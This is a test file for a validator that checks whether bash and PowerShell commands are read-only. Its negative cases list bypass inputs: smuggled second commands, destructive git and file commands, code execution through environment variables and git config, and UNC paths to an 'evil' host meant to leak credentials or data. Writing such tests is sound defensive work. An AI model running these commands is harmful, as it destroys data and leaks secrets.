import { describe, expect, test } from "vitest";
import { isReadOnlyCommand } from "./read-only";

describe("isReadOnlyCommand: bash", () => {
  test.each([
    "ls", "ls -la src", "pwd", "cat README.md", "head -n 20 src/app.ts", "grep -rn TODO src", "wc -l a b", "echo selesai",
    "git status", "git status -s", "git --no-pager log --oneline -5", "git diff HEAD~1 -- src/app.ts", "git diff --stat --cached",
    "git show HEAD^", "git log --since=2.days --author=reza", "git branch", "git branch -a", "git remote -v", "git stash list",
    "git rev-parse --abbrev-ref HEAD", "git status && git diff", "ls  -a",
  ])("hanya baca: %s", (command) => {
    expect(isReadOnlyCommand(command, "bash")).toBe(true);
  });

  test.each([
    // menulis lewat shell
    "echo x >> berkas", "echo x > berkas", "cat a>b", "ls 2>/dev/null", "ls 2>&1", "cat <<EOF", "cat <(rm x)",
    // pipa, rangkaian, substitusi, ekspansi, awalan env
    "ls | xargs rm", "ls; rm x", "ls & rm x", "ls || rm x", "ls && rm x", "ls &&", "&& ls", "ls &&& rm x", "ls\nrm x", "ls\rrm x", "ls\trm", "echo $(rm x)", "echo `rm x`",
    "echo $HOME", "ls {a,b}", "ls *.ts", "ls ?", "ls [ab]", "(rm x)", "FOO=1 ls", "GIT_EXTERNAL_DIFF=./x git diff", "ls \\; rm x", "ec\\ho x", "r\"\"m x", "ls 'a'", "ls # x", "ls !!",
    "ls\u00a0-a", "",  "   ",
    // program di luar daftar, atau jalur ke program
    "rm x", "touch a", "sed -i s/a/b/ f", "sed -n 1p f", "tee f", "sort -o f f", "uniq a b", "find . -delete", "tree -o f", "file -C", "date -s now", "cd /tmp", "cd x && git status",
    "npm test", "node -e 1", "bash -c ls", "env rm x", "command rm x", "./ls", "/bin/ls", "LS", "ls.exe", "xargs rm", "sleep 1",
    // git yang menulis atau menjalankan program
    "git", "git commit -m x", "git checkout .", "git reset --hard", "git clean -fd", "git push", "git diff --output=f", "git diff --outp=f", "git log --output f", "git diff --ext-diff",
    "git log --textconv", "git -c core.fsmonitor=./x status", "git -C .. status", "git --exec-path=. status", "git branch baru", "git branch -D main", "git branch -a baru", "git remote add x y",
    "git stash", "git stash drop", "git config alias.x y", "git grep -O x", "git tag v1", "git --no-pager",
    // jalur jaringan, juga di tengah kata (kredensial Windows, dan data keluar lewat DNS)
    "cat //host/share/a", "grep --file=//evil.example/s/x a", "grep -f//evil/s/x a", "grep --exclude-from=//evil/s/x a .", "wc --files0-from=//evil/s/x",
    "du --files0-from=//evil/s/x", "realpath --relative-to=//evil/s x", "cat a//b",
  ])("bukan hanya baca: %j", (command) => {
    expect(isReadOnlyCommand(command, "bash")).toBe(false);
  });

  test.each([undefined, null, 1, ["ls"], `ls ${"a".repeat(3000)}`])("bukan teks atau terlalu panjang (%#)", (command) => {
    expect(isReadOnlyCommand(command, "bash")).toBe(false);
  });
});

describe("isReadOnlyCommand: PowerShell", () => {
  test.each(["Get-ChildItem", "get-childitem -Recurse src", "Get-Content .\\src\\app.ts", "Select-String -Pattern TODO -Path src\\app.ts", "Test-Path C:\\work", "git status", "ls"])("hanya baca: %s", (command) => {
    expect(isReadOnlyCommand(command, "powershell")).toBe(true);
  });

  test.each([
    "Set-Content a x", "Remove-Item a", "echo x > a", "Get-Content a | Set-Content b", "Get-Content a; ri a", "& .\\x.ps1", ". .\\x.ps1", ".\\ls", "Get-Item (Remove-Item a)", "echo $(ri a)",
    "echo @args", "git diff HEAD,--output=a", "git --% status", "ls `\n ri a", "Get-ChildItem { ri a }", "Get-Content \\\\host\\share", "iex calc", "Invoke-Expression calc", "Out-File a",
    "git diff \u2013\u2013output=a", "Get-Content a\u2019;ri b",
    "gc -Path://evil/s/x", "gc -LiteralPath:\\\\evil\\s\\x", "gc FileSystem::\\\\evil\\s\\x", "Get-Content Microsoft.PowerShell.Core\\FileSystem:://evil/s/x",
    "Select-String -Path:\\\\evil\\s\\x -Pattern a", "Resolve-Path FileSystem:://evil/s", "Get-FileHash -LiteralPath://evil/s/x", "gc a\\/evil/s", "gc C::x",
    "gc x -OutVariable PSDefaultParameterValues", "gc x -ov a", "gc x -PipelineVariable a", "gc x -ev a", "gc x -WarningVariable a",
  ])("bukan hanya baca: %j", (command) => {
    expect(isReadOnlyCommand(command, "powershell")).toBe(false);
  });
});
